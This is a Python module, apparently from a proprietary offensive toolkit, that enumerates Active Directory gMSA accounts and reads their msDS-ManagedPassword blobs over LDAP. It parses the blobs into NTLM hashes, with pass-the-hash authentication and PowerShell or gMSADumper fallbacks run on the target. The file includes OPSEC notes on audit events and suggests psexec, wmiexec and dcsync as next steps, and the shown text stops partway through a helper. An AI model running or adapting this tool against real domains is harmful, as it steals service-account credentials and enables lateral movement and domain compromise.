"""
winxploit.modules.ad.gmsa - Group Managed Service Account Password Retrieval
==============================================================================

Reads the ``msDS-ManagedPassword`` attribute from Group Managed Service
Account (gMSA) objects via LDAP to recover the auto-rotated cleartext
password (NTLM hash).

**Mechanism**:

1. Authenticate to the target Domain Controller via LDAP.
2. Enumerate gMSA accounts by querying for ``objectClass=msDS-GroupManagedServiceAccount``.
3. For each gMSA (or a specific ``TARGET_ACCOUNT``), read the
   ``msDS-ManagedPassword`` attribute -- a binary blob containing the
   MSDS-MANAGEDPASSWORD_BLOB structure.
4. Parse the blob to extract the current password (raw UTF-16LE bytes).
5. Compute the NTLM hash from the raw password bytes.

**OPSEC Considerations**:

- Reading ``msDS-ManagedPassword`` is a standard LDAP read operation.
  Only principals listed in the ``msDS-GroupMSAMembership`` (PrincipalsAllowedToRetrieveManagedPassword)
  attribute are permitted to read it.
- No modifications are made to Active Directory.
- The LDAP query is logged as Event ID 4662 (DS Access) if auditing
  is enabled.

**Prerequisites**:

- Valid domain credentials.
- The authenticated principal must be in the ``PrincipalsAllowedToRetrieveManagedPassword``
  list for the target gMSA.
- Network access to the Domain Controller on port 389 (LDAP).

MITRE ATT&CK:
    - T1555 (Credentials from Password Stores)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import hashlib
import json
import logging
import struct
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filter for gMSA accounts
_LDAP_GMSA_FILTER = "(objectClass=msDS-GroupManagedServiceAccount)"
_LDAP_GMSA_FILTER_SPECIFIC = (
    "(&(objectClass=msDS-GroupManagedServiceAccount)"
    "(sAMAccountName={account}))"
)

# MSDS-MANAGEDPASSWORD_BLOB structure layout
# See: https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/
#      a9019740-3d73-46ef-a9ae-3ea8eb86ac2e
#
# Offset  Size    Field
# ------  ------  -----
#  0      USHORT  Version (must be 1)
#  2      USHORT  Reserved (must be 0)
#  4      ULONG   Length (total blob length)
#  8      USHORT  CurrentPasswordOffset
# 10      USHORT  PreviousPasswordOffset (0 if no previous password)
# 12      USHORT  QueryPasswordIntervalOffset
# 14      USHORT  UnchangedPasswordIntervalOffset
# Variable data follows the fixed header.
_BLOB_HEADER_FORMAT = "<HHLHHHH"
_BLOB_HEADER_SIZE = struct.calcsize(_BLOB_HEADER_FORMAT)  # 16 bytes
_BLOB_EXPECTED_VERSION = 1


# ---------------------------------------------------------------------------
# MSDS-MANAGEDPASSWORD_BLOB parser
# ---------------------------------------------------------------------------


def _parse_managed_password_blob(
    blob: bytes,
) -> dict[str, Any]:
    """Parse a raw MSDS-MANAGEDPASSWORD_BLOB and return extracted data.

    Args:
        blob: Raw binary blob from the ``msDS-ManagedPassword`` attribute.

    Returns:
        Dictionary with keys:
        - ``current_password``: Raw UTF-16LE password bytes.
        - ``previous_password``: Raw UTF-16LE previous password bytes or ``None``.
        - ``nt_hash``: NTLM hash of the current password (hex string).
        - ``previous_nt_hash``: NTLM hash of the previous password or ``""``.

    Raises:
        ValueError: If the blob is malformed or has an unexpected version.
    """
    if len(blob) < _BLOB_HEADER_SIZE:
        raise ValueError(
            f"Blob too short: {len(blob)} bytes (need at least {_BLOB_HEADER_SIZE})"
        )

    (
        version,
        reserved,
        length,
        current_pw_offset,
        previous_pw_offset,
        query_interval_offset,
        unchanged_interval_offset,
    ) = struct.unpack_from(_BLOB_HEADER_FORMAT, blob, 0)

    if version != _BLOB_EXPECTED_VERSION:
        raise ValueError(
            f"Unexpected blob version: {version} (expected {_BLOB_EXPECTED_VERSION})"
        )

    if length > len(blob):
        raise ValueError(
            f"Blob declares length {length} but only {len(blob)} bytes available"
        )

    # --- Extract current password ---
    if current_pw_offset == 0 or current_pw_offset >= length:
        raise ValueError(
            f"Invalid CurrentPasswordOffset: {current_pw_offset}"
        )

    # Determine end of current password region.
    # The password extends until the next field or end of blob.
    # Possible delimiters: PreviousPasswordOffset, QueryPasswordIntervalOffset,
    # UnchangedPasswordIntervalOffset, or Length.
    boundaries = [length]
    for offset in (
        previous_pw_offset,
        query_interval_offset,
        unchanged_interval_offset,
    ):
        if offset > current_pw_offset:
            boundaries.append(offset)
    current_pw_end = min(boundaries)

    current_password = blob[current_pw_offset:current_pw_end]

    # Strip trailing null bytes (UTF-16LE null terminator = 0x00 0x00).
    # The password itself IS the raw bytes; we only strip the final null
    # terminator pair if present.
    if len(current_password) >= 2 and current_password[-2:] == b"\x00\x00":
        current_password = current_password[:-2]

    # --- Compute NTLM hash for current password ---
    # NTLM hash = MD4(raw_password_bytes).
    # The password IS already the UTF-16LE encoded bytes.  We hash them
    # directly -- do NOT re-encode.
    nt_hash = hashlib.new("md4", current_password).hexdigest()

    # --- Extract previous password (if present) ---
    previous_password: bytes | None = None
    previous_nt_hash = ""
    if previous_pw_offset > 0 and previous_pw_offset < length:
        # Previous password ends at the next field after it.
        prev_boundaries = [length]
        for offset in (query_interval_offset, unchanged_interval_offset):
            if offset > previous_pw_offset:
                prev_boundaries.append(offset)
        previous_pw_end = min(prev_boundaries)
        previous_password = blob[previous_pw_offset:previous_pw_end]
        if (
            len(previous_password) >= 2
            and previous_password[-2:] == b"\x00\x00"
        ):
            previous_password = previous_password[:-2]
        if previous_password:
            previous_nt_hash = hashlib.new(
                "md4", previous_password
            ).hexdigest()

    return {
        "current_password": current_password,
        "previous_password": previous_password,
        "nt_hash": nt_hash,
        "previous_nt_hash": previous_nt_hash,
    }


# ---------------------------------------------------------------------------
# Module
# ---------------------------------------------------------------------------


class gMSAModule(BaseModule):
    """Read the auto-rotated password (NTLM hash) of Group Managed
    Service Accounts (gMSA) via LDAP.

    This module performs a read-only LDAP query to retrieve the
    ``msDS-ManagedPassword`` attribute and parse the password blob.

    **Retrieval strategy** (ordered by preference):

    1. **Native LDAP** (``ldap3`` on the attacker machine) -- direct,
       no dependency on target-side tooling.
    2. **PowerShell ADSI** -- fallback via session if ldap3 is unavailable.
    3. **gMSADumper** external tool -- last resort, args are sanitised.

    Typical usage::

        use ad/gmsa
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME svc_admin
        set PASSWORD AdminSvc2024!
        set TARGET_ACCOUNT svc_sql$
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/gmsa"
    description = (
        "Read gMSA (Group Managed Service Account) passwords via LDAP -- "
        "retrieve msDS-ManagedPassword attribute and extract NTLM hash"
    )
    authors = [
        "Dirk-jan Mollema (gMSADumper)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/",
        "https://github.com/micahvandeusen/gMSADumper",
        "https://www.thehacker.recipes/ad/movement/dacl/readgmsapassword",
        "https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e",
    ]
    mitre_attack = ["T1555"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "LDAP query for msDS-ManagedPassword attribute",
        "DS Access audit event (Event ID 4662) if enabled",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_ACCOUNT",
            description="Specific gMSA account to target (e.g. svc_sql$)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="USE_SSL",
            description="Use LDAPS (port 636) instead of plain LDAP",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check for gMSA accounts readable by the authenticated user."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_account = self.get_option("TARGET_ACCOUNT")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        # Enumerate gMSA accounts
        gmsa_accounts = await self._enumerate_gmsa(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, target_account,
        )

        if gmsa_accounts:
            names = ", ".join(a.get("samAccountName", "?") for a in gmsa_accounts)
            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=f"Found {len(gmsa_accounts)} gMSA account(s): {names}",
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.6,
            details="No gMSA accounts found (or no read permissions on msDS-ManagedPassword)",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Retrieve gMSA passwords via LDAP.

        Strategy (in order):
            1. Native LDAP via ``ldap3`` on the attacker machine.
            2. PowerShell ADSI query on the target (via session).
            3. External ``gMSADumper`` tool (sanitised arguments).
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_account = self.get_option("TARGET_ACCOUNT")
        ldap_port = self.get_option("LDAP_PORT")
        use_ssl = self.get_option("USE_SSL")

        output_lines.append("=" * 72)
        output_lines.append("  gMSA Password Retrieval")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:   {rhost}")
        output_lines.append(f"  Domain:      {domain}")
        output_lines.append(f"  Auth user:   {domain}\\{username}")
        if target_account:
            output_lines.append(f"  Target gMSA: {target_account}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate gMSA accounts
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Enumerating gMSA accounts ...")

            gmsa_accounts = await self._enumerate_gmsa(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, target_account,
            )

            if not gmsa_accounts:
                return ModuleResult.failure(
                    error=(
                        "No gMSA accounts found or no permissions to read "
                        "msDS-ManagedPassword"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Found {len(gmsa_accounts)} gMSA account(s)")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Read msDS-ManagedPassword for each account
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Reading msDS-ManagedPassword ...")
            output_lines.append("")

            recovered: list[dict[str, str]] = []

            for acct in gmsa_accounts:
                sam = acct.get("samAccountName", "Unknown")
                output_lines.append(f"[*] Processing: {sam}")

                gmsa_result = await self._read_gmsa_password(
                    session, rhost, ldap_port, domain, username, password,
                    ntlm_hash, sam, use_ssl=use_ssl,
                )

                if gmsa_result:
                    nt_hash = gmsa_result.get("nt_hash", "")
                    output_lines.append(f"[+]   NTLM Hash: {nt_hash}")
                    output_lines.append(
                        f"[+]   Method: {gmsa_result.get('method', 'unknown')}"
                    )

                    if gmsa_result.get("previous_nt_hash"):
                        output_lines.append(
                            f"[+]   Previous Hash: {gmsa_result['previous_nt_hash']}"
                        )

                    recovered.append({
                        "account": sam,
                        "nt_hash": nt_hash,
                        "previous_nt_hash": gmsa_result.get("previous_nt_hash", ""),
                        "method": gmsa_result.get("method", "unknown"),
                    })

                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=sam,
                        value=f"aad3b435b51404eeaad3b435b51404ee:{nt_hash}",
                        source="gMSA msDS-ManagedPassword",
                    ))
                else:
                    output_lines.append(
                        f"[-]   Failed to read password for {sam} "
                        "(may lack PrincipalsAllowedToRetrieve permissions)"
                    )

                output_lines.append("")

            if not recovered:
                return ModuleResult.failure(
                    error="Failed to retrieve any gMSA passwords",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("=" * 72)
            output_lines.append("  gMSA PASSWORD RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Accounts found:    {len(gmsa_accounts)}")
            output_lines.append(f"  Passwords recovered: {len(recovered)}")
            output_lines.append("")
            output_lines.append(f"  {'ACCOUNT':<30} {'NTLM HASH'}")
            output_lines.append("  " + "-" * 70)
            for entry in recovered:
                output_lines.append(
                    f"  {entry['account']:<30} "
                    f"aad3b435b51404eeaad3b435b51404ee:{entry['nt_hash']}"
                )
            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    Pass-the-hash with the recovered NTLM hash to impersonate "
                "the gMSA account"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            logger.exception("gMSA module failed")
            return ModuleResult.failure(
                error=f"gMSA password retrieval failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "accounts_found": len(gmsa_accounts),
                "passwords_recovered": len(recovered),
                "gmsa_accounts": gmsa_accounts,
                "recovered": recovered,
            },
            credentials_found=credentials,
            mitre_techniques_used=["T1555"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "credential/kerberos/dcsync",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check defense posture before execution."""
        warnings: list[str] = []

        # Warn about audit trail
        warnings.append(
            "Reading msDS-ManagedPassword generates Event ID 4662 "
            "(DS Access) if object access auditing is enabled on the DC."
        )

        # Verify credentials are provided
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        if not password and not ntlm_hash:
            warnings.append(
                "No credentials configured -- either PASSWORD or NTLM_HASH "
                "is required for LDAP authentication."
            )

        return warnings

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable.

        Uses sanitised arguments for the port-check command.
        """
        try:
            safe_host = sanitize_command_arg(str(host))
            safe_port = sanitize_command_arg(str(port))
            stdout, _, rc = await self._exec(
                session,
                f'powershell -NoProfile -Command "'
                f"(Test-NetConnection -ComputerName '{safe_host}' "
                f"-Port {safe_port} "
                f'-WarningAction SilentlyContinue).TcpTestSucceeded"',
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Native LDAP via ldap3 (attacker-side)
    # ======================================================================

    def _get_ldap3(self) -> Any | None:
        """Try to import ldap3; return the module or ``None``."""
        try:
            import ldap3  # noqa: F811
            return ldap3
        except ImportError:
            logger.debug("ldap3 not available on attacker machine")
            return None

    def _build_ldap_connection(
        self,
        ldap3_mod: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        use_ssl: bool = False,
    ) -> Any:
        """Create and bind an ldap3 Connection object.

        Args:
            ldap3_mod: The imported ``ldap3`` module.
            rhost: DC hostname or IP.
            ldap_port: LDAP port number.
            domain: AD domain name.
            username: Domain username.
            password: Cleartext password (or ``None``).
            ntlm_hash: NTLM hash for pass-the-hash (or ``None``).
            use_ssl: Whether to use LDAPS.

        Returns:
            A bound ``ldap3.Connection`` object.

        Raises:
            Exception: If connection or bind fails.
        """
        server = ldap3_mod.Server(
            rhost,
            port=ldap_port,
            use_ssl=use_ssl,
            get_info=ldap3_mod.ALL,
        )

        user_dn = f"{domain}\\{username}"

        if ntlm_hash and not password:
            # Pass-the-hash via NTLM authentication
            normalized = self._normalize_ntlm_hash(ntlm_hash)
            lm_hash, nt_hash = normalized.split(":")
            conn = ldap3_mod.Connection(
                server,
                user=user_dn,
                password=lm_hash + ":" + nt_hash,
                authentication=ldap3_mod.NTLM,
                auto_bind=True,
            )
        else:
            conn = ldap3_mod.Connection(
                server,
                user=user_dn,
                password=password or "",
                authentication=ldap3_mod.NTLM,
                auto_bind=True,
            )

        return conn

    def _native_ldap_enumerate(
        self,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_account: str | None = None,
        use_ssl: bool = False,
    ) -> list[dict[str, Any]]:
        """Enumerate gMSA accounts using native ldap3 (attacker-side).

        Returns:
            List of account dicts or empty list on failure.
        """
        ldap3_mod = self._get_ldap3()
        if ldap3_mod is None:
            return []

        base_dn = self._domain_to_base_dn(domain)

        if target_account:
            acct_name = target_account.rstrip("$") + "$"
            ldap_filter = _LDAP_GMSA_FILTER_SPECIFIC.format(account=acct_name)
        else:
            ldap_filter = _LDAP_GMSA_FILTER

        conn = None
        try:
            conn = self._build_ldap_connection(
                ldap3_mod, rhost, ldap_port, domain, username,
                password, ntlm_hash, use_ssl,
            )

            conn.search(
                base_dn,
                ldap_filter,
                attributes=[
                    "sAMAccountName",
                    "description",
                    "msDS-GroupMSAMembership",
                    "msDS-ManagedPasswordInterval",
                ],
            )

            accounts: list[dict[str, Any]] = []
            for entry in conn.entries:
                sam = str(entry.sAMAccountName) if hasattr(entry, "sAMAccountName") else "?"
                desc = ""
                if hasattr(entry, "description"):
                    try:
                        desc = str(entry.description)
                    except Exception:
                        desc = ""
                accounts.append({
                    "samAccountName": sam,
                    "description": desc,
                })

            logger.info("Native LDAP enumeration found %d gMSA account(s)", len(accounts))
            return accounts

        except Exception as exc:
            logger.debug("Native LDAP enumeration failed: %s", exc)
            return []
        finally:
            if conn is not None:
                try:
                    conn.unbind()
                except Exception:
                    pass

    def _native_ldap_read_password(
        self,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_sam: str,
        use_ssl: bool = False,
    ) -> dict[str, str] | None:
        """Read and parse msDS-ManagedPassword via native ldap3 (attacker-side).

        Returns:
            Dict with ``nt_hash``, ``previous_nt_hash``, ``method`` keys,
            or ``None`` on failure.
        """
        ldap3_mod = self._get_ldap3()
        if ldap3_mod is None:
            return None

        base_dn = self._domain_to_base_dn(domain)
        acct_name = target_sam.rstrip("$") + "$"
        ldap_filter = _LDAP_GMSA_FILTER_SPECIFIC.format(account=acct_name)

        conn = None
        try:
            conn = self._build_ldap_connection(
                ldap3_mod, rhost, ldap_port, domain, username,
                password, ntlm_hash, use_ssl,
            )

            conn.search(
                base_dn,
                ldap_filter,
                attributes=["msDS-ManagedPassword"],
            )

            if not conn.entries:
                logger.debug("No LDAP entries returned for %s", target_sam)
                return None

            entry = conn.entries[0]

            # Access raw binary value of msDS-ManagedPassword
            if not hasattr(entry, "msDS-ManagedPassword"):
                logger.debug("Entry for %s has no msDS-ManagedPassword attribute", target_sam)
                return None

            raw_attr = entry["msDS-ManagedPassword"]
            if not raw_attr.raw_values:
                logger.debug("msDS-ManagedPassword is empty for %s", target_sam)
                return None

            blob = raw_attr.raw_values[0]

            # Parse the MSDS-MANAGEDPASSWORD_BLOB structure
            parsed = _parse_managed_password_blob(blob)

            return {
                "nt_hash": parsed["nt_hash"],
                "previous_nt_hash": parsed.get("previous_nt_hash", ""),
                "method": "native_ldap",
            }

        except ValueError as exc:
            logger.warning("Blob parsing failed for %s: %s", target_sam, exc)
            return None
        except Exception as exc:
            logger.debug("Native LDAP password read failed for %s: %s", target_sam, exc)
            return None
        finally:
            if conn is not None:
                try:
                    conn.unbind()
                except Exception:
                    pass

    # ======================================================================
    # Fallback: PowerShell ADSI query (via session on target)
    # ======================================================================

    async def _powershell_adsi_enumerate(
        self,
        session: Any,
        domain: str,
        target_account: str | None = None,
    ) -> list[dict[str, Any]]:
        """Enumerate gMSA accounts via PowerShell ADSI on the target.

        This fallback runs a PowerShell command on the target via the
        session.  All user-supplied values are sanitised.

        Returns:
            List of account dicts or empty list on failure.
        """
        try:
            safe_domain = sanitize_command_arg(domain)
        except ValueError as exc:
            logger.warning("Domain name failed sanitisation: %s", exc)
            return []

        base_dn = self._domain_to_base_dn(safe_domain)

        if target_account:
            try:
                safe_account = sanitize_command_arg(
                    target_account.rstrip("$") + "$"
                )
            except ValueError as exc:
                logger.warning("Target account failed sanitisation: %s", exc)
                return []
            filter_str = (
                f"(&(objectClass=msDS-GroupManagedServiceAccount)"
                f"(sAMAccountName={safe_account}))"
            )
        else:
            filter_str = "(objectClass=msDS-GroupManagedServiceAccount)"

        # Build a PowerShell ADSI searcher command.  All interpolated
        # values have been sanitised above.
        ps_script = (
            f"$searcher = New-Object DirectoryServices.DirectorySearcher; "
            f"$searcher.SearchRoot = [ADSI]'LDAP://{sanitize_command_arg(base_dn)}'; "
            f"$searcher.Filter = '{sanitize_command_arg(filter_str)}'; "
            f"$searcher.PropertiesToLoad.AddRange(@('samaccountname','description')); "
            f"$results = $searcher.FindAll(); "
            f"$out = @(); "
            f"foreach ($r in $results) {{ "
            f"  $out += @{{ "
            f"    samAccountName = $r.Properties['samaccountname'][0]; "
            f"    description = if ($r.Properties['description']) {{ $r.Properties['description'][0] }} else {{ '' }} "
            f"  }} "
            f"}}; "
            f"$out | ConvertTo-Json -Compress"
        )

        try:
            stdout, stderr, rc = await self._exec(
                session,
                f'powershell -NoProfile -Command "{sanitize_command_arg(ps_script)}"',
            )
            if rc != 0 or not stdout.strip():
                logger.debug(
                    "PowerShell ADSI enumeration failed (rc=%d): %s",
                    rc, stderr,
                )
                return []

            try:
                data = json.loads(stdout.strip())
            except (json.JSONDecodeError, ValueError) as exc:
                logger.debug("Failed to parse PowerShell JSON output: %s", exc)
                return []

            # Normalise: single object vs array
            if isinstance(data, dict):
                data = [data]
            if not isinstance(data, list):
                return []

            return [
                {
                    "samAccountName": item.get("samAccountName", "?"),
                    "description": item.get("description", ""),
                }
                for item in data
                if isinstance(item, dict)
            ]

        except Exception as exc:
            logger.debug("PowerShell ADSI enumeration exception: %s", exc)
            return []

    async def _powershell_adsi_read_password(
        self,
        session: Any,
        domain: str,
        target_sam: str,
    ) -> dict[str, str] | None:
        """Read msDS-ManagedPassword via PowerShell ADSI on the target.

        Uses ADSI to read the raw binary blob and outputs hex-encoded
        bytes which are then parsed locally on the attacker side.

        Returns:
            Dict with ``nt_hash``, ``previous_nt_hash``, ``method`` or ``None``.
        """
        try:
            safe_domain = sanitize_command_arg(domain)
            safe_sam = sanitize_command_arg(target_sam.rstrip("$") + "$")
        except ValueError as exc:
            logger.warning("Argument sanitisation failed: %s", exc)
            return None

        base_dn = self._domain_to_base_dn(safe_domain)

        # Read the raw blob via ADSI and output as hex string
        ps_script = (
            f"$searcher = New-Object DirectoryServices.DirectorySearcher; "
            f"$searcher.SearchRoot = [ADSI]'LDAP://{sanitize_command_arg(base_dn)}'; "
            f"$searcher.Filter = '(&(objectClass=msDS-GroupManagedServiceAccount)"
            f"(sAMAccountName={safe_sam}))'; "
            f"$searcher.PropertiesToLoad.Add('msDS-ManagedPassword') | Out-Null; "
            f"$result = $searcher.FindOne(); "
            f"if ($result -and $result.Properties['msds-managedpassword']) {{ "
            f"  $blob = [byte[]]$result.Properties['msds-managedpassword'][0]; "
            f"  [System.BitConverter]::ToString($blob).Replace('-','') "
            f"}} else {{ "
            f"  Write-Output 'NOT_FOUND' "
            f"}}"
        )

        try:
            stdout, stderr, rc = await self._exec(
                session,
                f'powershell -NoProfile -Command "{sanitize_command_arg(ps_script)}"',
            )
            if rc != 0 or not stdout.strip():
                logger.debug(
                    "PowerShell ADSI password read failed (rc=%d): %s",
                    rc, stderr,
                )
                return None

            output = stdout.strip()
            if output == "NOT_FOUND":
                logger.debug("msDS-ManagedPassword not found via ADSI for %s", target_sam)
                return None

            # Convert hex string back to bytes and parse the blob
            try:
                blob = bytes.fromhex(output)
            except ValueError as exc:
                logger.debug("Failed to decode hex blob from ADSI: %s", exc)
                return None

            try:
                parsed = _parse_managed_password_blob(blob)
            except ValueError as exc:
                logger.warning("Blob parsing failed for %s: %s", target_sam, exc)
                return None

            return {
                "nt_hash": parsed["nt_hash"],
                "previous_nt_hash": parsed.get("previous_nt_hash", ""),
                "method": "powershell_adsi",
            }

        except Exception as exc:
            logger.debug("PowerShell ADSI password read exception: %s", exc)
            return None

    # ======================================================================
    # Fallback: gMSADumper external tool (sanitised)
    # ======================================================================

    async def _gmsadumper_enumerate(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[dict[str, Any]]:
        """Enumerate gMSA accounts via the external gMSADumper tool.

        All arguments are sanitised before being passed to the command.

        Returns:
            List of account dicts or empty list on failure.
        """
        try:
            cmd = self._build_gmsadumper_command(
                rhost, domain, username, password, ntlm_hash,
            )
        except ValueError as exc:
            logger.warning("gMSADumper command build failed: %s", exc)
            return []

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_gmsa_dumper_output(stdout)
        except Exception as exc:
            logger.debug("gMSADumper enumeration failed: %s", exc)

        return []

    async def _gmsadumper_read_password(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_sam: str,
    ) -> dict[str, str] | None:
        """Read gMSA password via the external gMSADumper tool.

        All arguments are sanitised before being passed to the command.

        Returns:
            Dict with ``nt_hash``, ``previous_nt_hash``, ``method`` or ``None``.
        """
        try:
            cmd = self._build_gmsadumper_command(
                rhost, domain, username, password, ntlm_hash,
            )
        except ValueError as exc:
            logger.warning("gMSADumper command build failed: %s", exc)
            return None

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0:
                parsed = self._parse_gmsa_hash(stdout, target_sam)
                if parsed:
                    parsed["method"] = "gmsadumper"
                    return parsed
        except Exception as exc:
            logger.debug("gMSADumper password read failed: %s", exc)

        return None

    def _build_gmsadumper_command(
        self,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> str:
        """Build a sanitised gMSADumper command string.

        All user-provided values are passed through
        :func:`sanitize_command_arg` to prevent command injection.

        Returns:
            The safe command string.

        Raises:
            ValueError: If any argument fails sanitisation.
        """
        safe_domain = sanitize_command_arg(domain)
        safe_rhost = sanitize_command_arg(str(rhost))
        safe_username = sanitize_command_arg(username)

        parts = [
            "gMSADumper.py",
            "-d", safe_domain,
            "-l", safe_rhost,
            "-u", safe_username,
        ]
        if password:
            safe_password = sanitize_command_arg(password)
            parts.extend(["-p", safe_password])
        if ntlm_hash:
            safe_hash = sanitize_command_arg(
                self._normalize_ntlm_hash(ntlm_hash)
            )
            parts.extend(["-hashes", safe_hash])

        return " ".join(parts)

    # ======================================================================
    # Orchestration helpers
    # ======================================================================

    async def _enumerate_gmsa(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_account: str | None = None,
    ) -> list[dict[str, Any]]:
        """Enumerate gMSA accounts using the three-tier strategy.

        1. Native LDAP (ldap3 on attacker).
        2. PowerShell ADSI (on target via session).
        3. gMSADumper external tool.
        """
        use_ssl = self.get_option("USE_SSL")

        # --- Strategy 1: Native LDAP (attacker-side) ---
        logger.debug("Trying native LDAP enumeration ...")
        accounts = self._native_ldap_enumerate(
            rhost, ldap_port, domain, username, password,
            ntlm_hash, target_account, use_ssl=use_ssl,
        )
        if accounts:
            logger.info("gMSA enumeration succeeded via native LDAP")
            return accounts

        # --- Strategy 2: PowerShell ADSI (target-side) ---
        logger.debug("Trying PowerShell ADSI enumeration ...")
        accounts = await self._powershell_adsi_enumerate(
            session, domain, target_account,
        )
        if accounts:
            logger.info("gMSA enumeration succeeded via PowerShell ADSI")
            return accounts

        # --- Strategy 3: gMSADumper external tool ---
        logger.debug("Trying gMSADumper enumeration ...")
        accounts = await self._gmsadumper_enumerate(
            session, rhost, domain, username, password, ntlm_hash,
        )
        if accounts:
            logger.info("gMSA enumeration succeeded via gMSADumper")
            return accounts

        return []

    async def _read_gmsa_password(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_sam: str,
        use_ssl: bool = False,
    ) -> dict[str, str] | None:
        """Read and parse msDS-ManagedPassword using the three-tier strategy.

        1. Native LDAP (ldap3 on attacker).
